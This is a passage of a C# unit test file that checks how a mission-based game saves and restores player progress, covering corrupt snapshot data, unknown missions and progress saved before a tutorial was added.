        Assert.Equal(1, restored.Progress(SloppyIntern).HintsUnlocked);
        Assert.Equal(1, restored.ActiveProgress.FailedAttempts);
    }

    [Theory]
    [InlineData(null)]
    [InlineData("")]
    [InlineData("not json")]
    [InlineData("""{ "version": 99 }""")]
    public void Snapshot_CorruptDataIsIgnored(string? json)
    {
        Assert.Null(GameState.DeserializeSnapshot(json));
    }

    [Fact]
    public void Snapshot_WithLockedOrUnknownActiveMission_FallsBackSafely()
    {
        var snapshot = new GameProgressSnapshot
        {
            ActiveMissionId = "needle-in-the-log-stack",
            Missions = { ["deleted-mission"] = new MissionProgressSnapshot { Completed = true, PointsEarned = 999 } },
        };

        var state = new GameState(Catalog, snapshot);

        Assert.Equal("first-steps", state.ActiveMission.Id);
        Assert.Equal(0, state.TotalScore);
    }

    [Fact]
    public void ProgressSavedBeforeTheTutorialExisted_StaysUnlocked()
    {
        // Players who started before the tutorial was added have solved missions but not the tutorial.
        var snapshot = new GameProgressSnapshot
        {
            ActiveMissionId = "needle-in-the-log-stack",
            Missions =
            {
                ["sloppy-intern"] = new MissionProgressSnapshot { Completed = true, PointsEarned = 100 },
                ["hidden-in-the-shadows"] = new MissionProgressSnapshot { Completed = true, PointsEarned = 100 },
            },
        };

        var state = new GameState(Catalog, snapshot);

        Assert.Equal("needle-in-the-log-stack", state.ActiveMission.Id);
        Assert.True(state.IsUnlocked(SloppyIntern));
        Assert.True(state.IsUnlocked(Catalog.Find("hidden-in-the-shadows")!));
        Assert.True(state.IsUnlocked(Tutorial));
        Assert.True(state.IsSkipped(Tutorial));
        Assert.False(state.IsSkipped(Catalog.Find("needle-in-the-log-stack")!));
        Assert.False(state.IsSkipped(SloppyIntern));
    }
}
